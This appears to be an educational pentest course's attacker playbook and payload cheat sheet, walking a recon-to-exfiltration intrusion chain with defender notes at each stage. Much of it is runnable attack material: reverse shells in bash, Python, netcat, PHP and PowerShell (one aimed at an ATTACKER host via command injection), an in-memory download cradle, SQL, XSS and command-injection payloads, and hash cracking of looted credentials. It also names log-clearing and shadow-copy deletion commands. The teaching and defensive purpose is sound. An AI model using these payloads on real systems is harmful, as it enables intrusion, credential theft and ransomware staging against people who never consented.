# Ethical Edge — Attacker Playbook & Payload Reference

This is the full attacker workflow — how a real intrusion actually chains
together, stage by stage — plus every payload and command the course uses,
grouped by lesson at the end.

## Read this first — authorization and scope

A real attacker and a professional penetration tester run the *same* steps in
the *same* order. The only thing that separates a pentester from a criminal is
a signed **scope agreement**: a written document from the system's owner that
says which hosts, which accounts, which hours, and what's off-limits. Without
it, every command below is a felony (CFAA in the US, Computer Misuse Act in the
UK, equivalents everywhere else).

So when this guide says "the attacker now…", picture a pentester working a job
they were hired and authorized to do. Everything hands-on in this course stays
on targets that are legal for *you*, with no paperwork:

- **`127.0.0.1` / your own lab VMs** — your machine, your rules.
- **`scanme.nmap.org`** — the one internet host Nmap explicitly licenses for
  scan practice. Light scans only; it's shared.

**Never point these at a site you don't own or haven't been contracted to
test — not "just the recon part," not "just one scan."** Unsolicited scanning
is itself the first logged event of an intrusion, and it's where a lot of
amateurs get caught. The realism here is in understanding the *chain*, not in
firing it at strangers.

Every stage below is paired with **how a defender sees it** and **how to shut
it down**, because this course teaches both sides of the same move.

Run `./setup-macos.sh` first — it installs every tool and the wordlists
(`~/wordlists/rockyou.txt`, `~/wordlists/common.txt`) that hashcat, ffuf, and
gobuster need but don't ship with.

---

# How a real engagement actually runs

An intrusion is almost never one magic payload. It's a chain, and each link
only exists because the previous one succeeded. The industry model for this is
the **Cyber Kill Chain** / **MITRE ATT&CK**, but on the ground it looks like
the five stages below. We'll walk a realistic scenario end to end against the
course's own lab web app — the deliberately-broken Flask target from lesson
P.2 running on `127.0.0.1:5000`, plus a lab VM — so you see how the isolated
payloads in each lesson actually connect.

> **The scenario:** you're a pentester hired to assess `shop.internal.lab`
> (your lab VM). You have a scope letter, a start date, and nothing else — no
> credentials, no source code. This is a "black-box external" test, the same
> starting position a real attacker has.

---

## Stage 1 — Reconnaissance (map the target)

**Goal:** turn "a hostname" into "a list of doors." You touch the target as
little and as quietly as possible, because scanning is noisy and logged.

```bash
# What's alive and what's running? Service + default-script scan.
nmap -sV -sC scanme.nmap.org          # practice host; on a job: your scoped IP
# → 22/tcp ssh OpenSSH 8.9, 80/tcp http nginx 1.18, 443/tcp ssl/http

# Dig into the web service with NSE scripts
nmap --script http-enum -p80 scanme.nmap.org     # known interesting paths
nmap --script ssl-enum-ciphers -p443 TARGET      # grade the TLS config

# Find hidden paths the nav doesn't link (your own lab server here)
python3 -m http.server 8000           # stand up a throwaway target to practice on
ffuf -u http://127.0.0.1:8000/FUZZ -w ~/wordlists/common.txt
gobuster dir -u http://127.0.0.1:8000 -w ~/wordlists/common.txt -x php,txt,zip
# → /admin  /backup.zip  /api  /login   <- the real attack surface
```

**What the attacker is thinking:** old software versions = known CVEs. Hidden
`/admin` or `/backup.zip` = misconfiguration (lesson 2.7). An `/api` with
numeric IDs = possible IDOR (2.4). A `/login` with no rate limit = credential
stuffing (2.9). Recon decides *which* of the later lessons' payloads are even
worth trying.

**Defender sees:** a single IP hitting hundreds of URLs in seconds, a flood of
404/403s, odd User-Agents (`ffuf`, `gobuster`, `Nmap`). This is the earliest
and easiest point to catch an intrusion.
```bash
python3 -m http.server 8000 2>&1 | grep -E " 404 | 403 "   # burst = someone fuzzing you
```
**Defense:** patch/upgrade exposed services, remove `/backup.zip`-style
leftovers, put admin behind auth + IP allowlist, add rate limiting and a WAF
that blocks scanner signatures. Recon you can't see, you can't stop.

---

## Stage 2 — Initial access (get your first foothold)

**Goal:** turn one of those doors into code or data you shouldn't have. You
reach for the *cheapest* bug first — the one that needs no credentials.

```bash
# The login form recon found — try SQL injection auth bypass
curl "http://127.0.0.1:5000/login?user=admin&pw=' OR '1'='1"
# resulting query:  SELECT * FROM users WHERE user='admin' AND pw='' OR '1'='1'
# → welcome admin        <- logged in as admin without a password

# A search/echo field — test for reflected XSS to steal a session later
curl "http://127.0.0.1:5000/hello?name=<script>alert(1)</script>"

# A "ping" / diagnostics feature — test for command injection
curl "http://127.0.0.1:5000/ping?host=127.0.0.1;id"
# → ping output, THEN: uid=33(www-data) gid=33(www-data)   <- we can run commands
```

**What the attacker is thinking:** command injection is the jackpot — it means
arbitrary code execution as the web user. That's the bridge to Stage 3. SQLi
might dump the user table (feeding Stage 4's password cracking). XSS is a
longer game (steal an admin cookie → session hijack, lesson 2.3). In a real
breach, *one* of these lands and the rest are noise.

Other first-foothold paths this course covers, all found the same way:
IDOR (`/api/invoices/{id}` — read other people's data, 2.4), SSRF (make the
server fetch internal URLs, 2.8), path traversal / malicious upload (2.6),
exposed secrets in a leaked `.git` or `backup.zip` (2.7).

**Defender sees:** SQL metacharacters and `<script>` in access logs; a web
process suddenly spawning `/bin/sh`; 500 errors leaking stack traces.
```bash
grep -E "('|union|select|<script|onerror|;|\$\(|\|)" access.log
```
**Defense:** parameterized queries (never string-build SQL), output encoding,
never `shell=True` on user input, authorization checks on every object, an
allowlist for any server-side fetch. The Level 2 labs' `patched.py` is the fix
for each one — and the `test_*.py` proves the exploit dies against it.

---

## Stage 3 — Exploitation → a real shell

**Goal:** upgrade that command-injection foothold into an interactive session
you can work from. This is where the reverse shell (P.1) enters.

```bash
# Listener on YOUR machine (the pentester's box), window A
nc -lvnp 4444

# Delivered THROUGH the Stage-2 command injection (window B here = the target).
# In a real breach this string is the value of ?host=, not typed by hand:
bash -i >& /dev/tcp/127.0.0.1/4444 0>&1
#   ...or, chained through the injection point:
#   curl "http://TARGET:5000/ping?host=127.0.0.1;bash -i >& /dev/tcp/ATTACKER/4444 0>&1"

# Target has no bash /dev/tcp? Fall back by what's installed:
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("127.0.0.1",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 127.0.0.1 4444 >/tmp/f
php -r '$s=fsockopen("127.0.0.1",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# Make the clumsy shell usable (every real operator does this immediately)
python3 -c 'import pty;pty.spawn("/bin/bash")'   # on the target
# Ctrl-Z, then on your side:  stty raw -echo; fg
export TERM=xterm                                 # back on the target
```

> In the lab this all loops over `127.0.0.1` — your laptop talking to itself,
> a self-contained simulation. On a real engagement `ATTACKER` is the
> pentester's listening box. The *strings* are identical; the understanding is
> the point, not establishing a shell on anyone else's machine.

**What the attacker is thinking:** I now have a shell as `www-data` — a
low-privilege user. That's a foothold, not a win. Next I need more privilege
(Stage 4) and a way back in that survives a reboot.

**Defender sees:** a service process (nginx/php/python) spawning an
interactive shell, and holding an outbound socket to a random IP.
```bash
lsof -i -nP | grep -E 'bash|python|nc|sh '      # a shell holding a network socket
ps -ef | grep -E 'dev/tcp|pty.spawn|-i'          # the payload's fingerprints
```
**Defense:** **egress filtering** — this is the big one. The reverse shell only
connects because the box is allowed to make arbitrary outbound connections.
Lock outbound to the few destinations the server actually needs and the shell
never calls home, *even if Stage 2 succeeded*. Add EDR that alerts on
"service process → interactive shell," run the app as a low-priv user in a
container with no shell tools and a read-only filesystem.

---

## Stage 4 — Post-exploitation (escalate, loot, pivot)

**Goal:** go from "a shell as a nobody user" to "control of the system and its
data." Three things happen here, usually in this order.

**4a. Privilege escalation** (lesson 3.1) — find a misconfigured `sudo`, a
writable `PATH` directory, a SUID binary, and become `root`.

**4b. Loot credentials and crack them** (lessons 1.3 / P.4). The database you
reached via SQLi, or the `/etc/shadow` you read as root, is full of password
hashes. You take them offline and crack them — offline means no lockouts, no
logs, unlimited guesses.
```bash
# A hash you looted (generate your own to practice — never crack real creds)
printf 'autumn2024' | md5 -q > hashes.txt                     # macOS
printf 'autumn2024' | md5sum | cut -d' ' -f1 > hashes.txt     # Linux/Kali
# → ead018281e009007d0bf712e5e447cf8

hashcat -m 0 -a 0 hashes.txt ~/wordlists/rockyou.txt                                   # dictionary
hashcat -m 0 -a 0 hashes.txt ~/wordlists/rockyou.txt -r $(brew --prefix)/share/hashcat/rules/best64.rule  # + rules
hashcat -m 0 -a 3 hashes.txt '?l?l?l?l?l?l?d?d?d?d'                                     # mask
john --format=raw-md5 --wordlist=~/wordlists/rockyou.txt --rules hashes.txt            # john, same job
```
Cracked passwords get **reused** — the same `admin:autumn2024` often unlocks
SSH, the VPN, email, cloud consoles. That reuse is how one web bug becomes a
full-domain compromise.

**4c. Pivot and persist.** With creds in hand the attacker moves to the next
box (lateral movement, 3.7), repeats recon from the inside, and plants a way
back in (a cron job, an SSH key, a new account). In Active Directory
environments this is where whole domains fall (3.3).

**Defender sees:** a `www-data` process reading `/etc/shadow`; the same account
logging into many hosts in a short window (lateral-movement fan-out, lab 3.7);
new cron jobs / SSH keys / accounts.
**Defense:** least privilege and patched `sudo`/SUID (3.1); store passwords with
**bcrypt/scrypt/Argon2 + a unique salt**, never MD5/SHA1 — that single storage
choice makes looted hashes economically worthless to crack (lab 1.3's
`patched.py` proves bcrypt is ~a million× slower to attack); block
known-breached passwords at signup (HIBP); enforce MFA so a cracked password
alone isn't enough; segment the network so one box can't reach every other.

---

## Stage 5 — Actions on objective & cleanup

**Goal:** do the thing the whole chain was *for* — and, if the attacker is
criminal, hide it. (A pentester instead **documents** everything meticulously
here and removes only their own test artifacts.)

Depending on motive this stage is: exfiltrate the customer database, deploy
ransomware (3.9), set up long-term espionage, or stage a supply-chain implant
(3.10). A criminal then clears logs, deletes their reverse-shell binary, and
times exfiltration to blend into normal traffic.

**What a pentester does instead:** stops at proof (a screenshot, a benign
`flag.txt`), writes up the full chain with the exact request that worked at
each stage, and hands over the fix list — which is Stages 1–4's "Defense"
boxes, in order. That report is the deliverable; see capstone **C.1 (Put It to
Work)**.

**Defender sees / Defense (the blue-team win condition):** this is why you keep
**tamper-evident, centralized logs** (a logged-in attacker can't quietly erase
logs shipped off-box in real time), **immutable/offline backups** so ransomware
has nothing to hold hostage (lab 3.9's restore drill), **egress monitoring** to
catch bulk exfiltration, and **file-integrity monitoring** (3.9's canary-file
tripwire) to catch tampering. Defense in depth means even a perfect Stages 1–4
still trips a wire at Stage 5.

---

## The chain in one view

| Stage | Attacker move | Course lesson | The defense that breaks the chain here |
|-------|---------------|---------------|----------------------------------------|
| 1 Recon | nmap, ffuf, gobuster | P.3 | patch versions, hide admin, rate limit, WAF |
| 2 Initial access | SQLi / XSS / cmdi / IDOR / SSRF | P.2, 2.2–2.8 | parameterize, encode, no `shell=True`, authz checks |
| 3 Exploitation | reverse shell | P.1 | **egress filtering**, EDR, least-priv container |
| 4 Post-exploit | privesc + crack hashes + pivot | 3.1, 1.3/P.4, 3.7, 3.3 | least privilege, **bcrypt+salt**, MFA, segmentation |
| 5 Objective/cleanup | exfil / ransomware / hide | 3.9, 3.10, C.1 | offline backups, tamper-proof logs, egress + FIM |

**The lesson of the chain:** you don't need to stop every stage — you need to
break *one* link on a hardened target, and a real network gives the defender
five chances. That's defense in depth.

---

# The same chain on Windows (PowerShell)

Most of the payloads above are Linux/macOS (bash, `/dev/tcp`, `/etc/shadow`).
A huge share of real targets — corporate laptops, Active Directory, file
servers — are **Windows**, and there the attacker's language is **PowerShell**.
The *chain is identical* (recon → access → shell → escalate/loot → objective);
only the commands change. Everything here targets your **own Windows lab VM**
or `127.0.0.1`. Build the VM from a free
[Windows evaluation / dev image](https://developer.microsoft.com/windows/downloads/virtual-machines/)
in UTM/VMware on Apple Silicon — never a machine you don't own.

> **Why defenders care about PowerShell specifically:** it's signed, built in,
> and trusted, so attackers "live off the land" with it to avoid dropping
> malware. That's exactly why modern Windows logs it so heavily — see the
> detection notes in each stage.

## Stage 1 — Recon (from a foothold, looking around Windows)
```powershell
# Host & user context
whoami /all                         # your groups + privileges (look for SeImpersonate etc.)
systeminfo                          # OS build/patch level → which privesc CVEs apply
Get-LocalUser; Get-LocalGroupMember Administrators

# Network & domain
ipconfig /all; Get-NetTCPConnection -State Listen
nltest /dclist:lab.local            # find domain controllers (AD, lesson 3.3)
Get-ADUser -Filter * -Properties * | select SamAccountName,MemberOf   # if RSAT present
```
**Defender sees:** burst of discovery cmdlets; `net`/`nltest`/`whoami` from a
non-admin process. **Defense:** this maps to ATT&CK Discovery — alert on
recon-cmdlet clusters, limit who can read AD, keep patch levels high so
`systeminfo` reveals nothing exploitable.

## Stage 2–3 — Initial access & reverse shell (PowerShell)
The Windows equivalent of the bash `/dev/tcp` one-liner. Listener on your box
(`nc -lvnp 4444` on the Mac/Linux attacker, or `ncat` on Windows):
```powershell
# PowerShell reverse shell (all one line; loops to 127.0.0.1 in the lab)
$c=New-Object Net.Sockets.TCPClient('127.0.0.1',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([Text.Encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()}
```
```powershell
# "Download cradle" — pull a script from YOUR OWN lab web server and run it in memory
#   (python3 -m http.server 8000 on your attacker box serves the script)
IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1:8000/lab.ps1')
powershell -nop -w hidden -enc <base64>   # the encoded-command form attackers use to obfuscate
```
**What the attacker is thinking:** run in memory (`IEX`), never touch disk, so
file-based antivirus has nothing to scan. The `-enc`/`-EncodedCommand` form
hides the payload from a casual look at the command line.

**Defender sees (this is the loud part on modern Windows):**
- **Script Block Logging** (Event ID **4104**, *Microsoft-Windows-PowerShell/
  Operational*) records the *decoded* script even when it was `-enc`'d or
  `IEX`'d in memory — obfuscation doesn't beat it.
- **AMSI** (Antimalware Scan Interface) feeds the script to Defender *at
  execution*, in memory, and blocks known-malicious content.
- **Module logging** (4103) and **transcription** capture pipeline detail.
- Outbound TCP from `powershell.exe` to an odd IP = the same reverse-shell tell
  as Linux.

**Defense:** enable Script Block Logging + transcription via GPO; keep
**Defender / AMSI** on (attackers spend real effort on "AMSI bypasses" — that
effort is itself the signal); **Constrained Language Mode** +
**WDAC/AppLocker** stop arbitrary script objects and unsigned scripts; egress
filtering (same as Linux) kills the call-home.

## Stage 4 — Post-exploitation on Windows (escalate + loot creds)
```powershell
# Privilege escalation leads (run your own lab tooling here)
#   PowerUp / winPEAS enumerate unquoted service paths, weak service perms,
#   AlwaysInstallElevated, token privileges — all on your lab VM only.

# Credential theft — THE Windows move. mimikatz dumps hashes/tickets from LSASS:
#   sekurlsa::logonpasswords        <- conceptual reference, like msfvenom above;
#   we do NOT run it against anything but a throwaway lab VM.
# Pass-the-hash / Kerberoasting then reuse those creds across the domain (3.3).
```
Looted **NTLM hashes** crack with the same tools as P.4, just a different mode:
```bash
hashcat -m 1000 ntlm_hashes.txt ~/wordlists/rockyou.txt -r best64.rule   # -m 1000 = NTLM
hashcat -m 13100 kerberoast.txt ~/wordlists/rockyou.txt                   # -m 13100 = Kerberoast TGS
```
**Defender sees:** process reading **LSASS** memory (classic mimikatz tell);
abnormal Kerberos ticket requests (Kerberoasting); the same account
authenticating to many hosts (lateral movement, lab 3.7).
**Defense:** **Credential Guard** (isolates LSASS secrets), **LSASS
protection (PPL)**, LAPS for unique local-admin passwords, tiered admin so a
workstation admin can't touch a domain controller, MFA, and — again —
bcrypt/Argon2 for any password you store yourself. Disable NTLM where you can.

## Stage 5 — Objective & cleanup (Windows specifics)
A criminal clears the **Windows Event Log** (`wevtutil cl Security`) and deletes
**Volume Shadow Copies** before ransomware (`vssadmin delete shadows /all` — a
textbook ransomware precursor). **Defender sees / Defense:** ship Windows logs
off-box in real time so a local `wevtutil cl` can't erase them; alert on
`vssadmin delete shadows` (almost always malicious); keep offline backups
(lab 3.9). Same win condition as Linux: defense in depth trips a wire even
after a clean Stages 1–4.

---

# Payload quick-reference (by lesson)

Isolated strings for when you just need the syntax. Same guardrails: lab /
`127.0.0.1` / `scanme.nmap.org` only.

## P.1 — Reverse shells (`payloads-reverse-shells.html`)
```bash
nc -lvnp 4444                                                        # listener
bash -i >& /dev/tcp/127.0.0.1/4444 0>&1                              # bash classic
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("127.0.0.1",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 127.0.0.1 4444 >/tmp/f   # nc + pipe
php -r '$s=fsockopen("127.0.0.1",4444);exec("/bin/sh -i <&3 >&3 2>&3");'                 # php
python3 -c 'import pty;pty.spawn("/bin/bash")'; export TERM=xterm                        # TTY upgrade
# conceptual only (not generated in-course):
msfvenom -p linux/x64/shell_reverse_tcp LHOST=127.0.0.1 LPORT=4444 -f elf -o shell.elf
```

## P.2 — Injection via curl (`payloads-injection.html`)
```bash
curl "http://127.0.0.1:5000/login?user=admin&pw=' OR '1'='1"          # SQLi auth bypass
curl "http://127.0.0.1:5000/hello?name=<script>alert(1)</script>"      # reflected XSS
curl "http://127.0.0.1:5000/ping?host=127.0.0.1;id"                    # command injection
```

## P.3 — Recon (`payloads-recon.html`)
```bash
nmap -sV -sC scanme.nmap.org
nmap --script vuln scanme.nmap.org
nmap --script http-enum -p80 scanme.nmap.org
nmap --script ssl-enum-ciphers -p443 TARGET
ffuf -u http://127.0.0.1:8000/FUZZ -w ~/wordlists/common.txt
gobuster dir -u http://127.0.0.1:8000 -w ~/wordlists/common.txt -x php,txt,zip
```

## P.4 — Password cracking (`payloads-cracking.html`)
```bash
printf 'autumn2024' | md5 -q > hashes.txt                              # macOS (md5sum not default)
printf 'autumn2024' | md5sum | cut -d' ' -f1 > hashes.txt              # Linux/Kali
# → ead018281e009007d0bf712e5e447cf8
hashcat -m 0 -a 0 hashes.txt ~/wordlists/rockyou.txt
hashcat -m 0 -a 0 hashes.txt ~/wordlists/rockyou.txt -r $(brew --prefix)/share/hashcat/rules/best64.rule
hashcat -m 0 -a 3 hashes.txt '?l?l?l?l?l?l?d?d?d?d'
john --format=raw-md5 --wordlist=~/wordlists/rockyou.txt --rules hashes.txt
python3 -c 'import bcrypt;print(bcrypt.hashpw(b"autumn2024",bcrypt.gensalt()).decode())' > bc.txt
hashcat -m 3200 -a 0 bc.txt ~/wordlists/rockyou.txt                    # feel bcrypt resist
```
Hash modes: `-m 0` MD5, `-m 100` SHA1, `-m 3200` bcrypt. Speeds are
hardware-dependent — MD5 in the billions/sec on a modern GPU, bcrypt (cost 12)
in the single-to-low-thousands/sec.

## Windows / PowerShell (lab VM or `127.0.0.1` only)
```powershell
whoami /all; systeminfo; Get-LocalGroupMember Administrators         # recon
nltest /dclist:lab.local; Get-NetTCPConnection -State Listen         # network/AD recon
# reverse shell (one line, loops to 127.0.0.1 in the lab):
$c=New-Object Net.Sockets.TCPClient('127.0.0.1',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([Text.Encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()}
IEX (New-Object Net.WebClient).DownloadString('http://127.0.0.1:8000/lab.ps1')   # in-memory download cradle
powershell -nop -w hidden -enc <base64>                               # encoded-command form
```
```bash
hashcat -m 1000  ntlm_hashes.txt ~/wordlists/rockyou.txt -r best64.rule   # crack looted NTLM
hashcat -m 13100 kerberoast.txt  ~/wordlists/rockyou.txt                  # crack Kerberoast tickets
```
Detection: Script Block Logging (Event 4104, decodes `-enc`/`IEX`), AMSI +
Defender, module logging (4103), transcription, LSASS-read alerts.
Defense: Constrained Language Mode, WDAC/AppLocker, Credential Guard, LAPS,
egress filtering, MFA. (mimikatz / PowerUp referenced conceptually only —
lab VM targets only.)

## Lab exploit strings (run by the `labs/` test suite, Flask test client, no network)

| Lab | Payload / technique |
|-----|---------------------|
| 2.2a SQLi | `admin' --` login bypass; `x' UNION SELECT username, password FROM users --` |
| 2.2b XSS | `<script>alert(1)</script>` and `<img onerror=...>` reflected into the page |
| 2.2c Command injection | `host=example.lab; id` shelled out via `shell=True` |
| 2.2d NoSQL/LDAP | `$ne` / `$gt` operator injection |
| 2.2e SSTI | `{{7*7}}`, `{{config.SECRET_KEY}}` template evaluation |
| 2.4 IDOR | enumerating `/api/invoices/{id}` to read/edit another user's record |
| 2.6 Path traversal | `../secret.txt`, `../../etc/passwd`, `..%2fsecret.txt` |
| 2.8 SSRF | `http://127.0.0.1/admin`, DNS-rebind to `10.0.0.5` |
| 3.2 Buffer overflow | oversized input overruns a fixed C buffer (needs a compiler) |

The full, runnable version of each lives in `labs/<lesson>/vulnerable.py`, its
fix in `patched.py`, and the proof in `test_*.py`.
